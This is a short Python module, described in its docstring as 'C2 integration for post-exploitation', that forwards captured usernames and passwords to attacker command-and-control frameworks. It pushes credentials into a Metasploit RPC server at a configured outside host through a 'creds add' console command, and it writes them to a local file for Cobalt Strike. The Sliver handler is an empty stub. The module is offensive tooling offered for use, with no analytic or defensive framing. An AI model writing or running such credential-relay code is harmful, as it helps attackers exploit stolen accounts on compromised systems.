"""C2 integration for post-exploitation."""
import logging
from typing import Dict

logger = logging.getLogger(__name__)

class C2Integration:
    def __init__(self, type: str, host: str, port: int, token: str = None, password: str = None):
        self.type = type
        self.host = host
        self.port = port
        self.token = token
        self.password = password
        self._msf_client = None

    def send_credentials(self, credentials: dict):
        logger.info("Sending credentials to %s", self.type)
        
        if self.type == 'metasploit':
            self._send_to_metasploit(credentials)
        elif self.type == 'cobaltstrike':
            self._send_to_cobaltstrike(credentials)
        elif self.type == 'sliver':
            self._send_to_sliver(credentials)

    def _send_to_metasploit(self, creds: Dict):
        try:
            from pymetasploit3 import MsfRpcClient
            
            if not self._msf_client:
                if self.password:
                    self._msf_client = MsfRpcClient(self.password, server=self.host, port=self.port)
                else:
                    self._msf_client = MsfRpcClient(self.token, server=self.host, port=self.port, ssl=True)
            
            console = self._msf_client.consoles.console()
            cmd = f'creds add user={creds.get("username")} pass={creds.get("password")}\n'
            console.write(cmd)
            console.destroy()
            logger.info("Credentials sent to Metasploit")
            
        except ImportError:
            logger.error("pymetasploit3 not installed")
        except Exception as e:
            logger.error("Metasploit error: %s", e)

    def _send_to_cobaltstrike(self, creds: Dict):
        with open("cobalt_strike_creds.txt", "a") as f:
            f.write(f"{creds.get('username')}:{creds.get('password')}\n")
        logger.info("Credentials saved for Cobalt Strike")

    def _send_to_sliver(self, creds: Dict):
        logger.info("Sliver integration - credentials received")
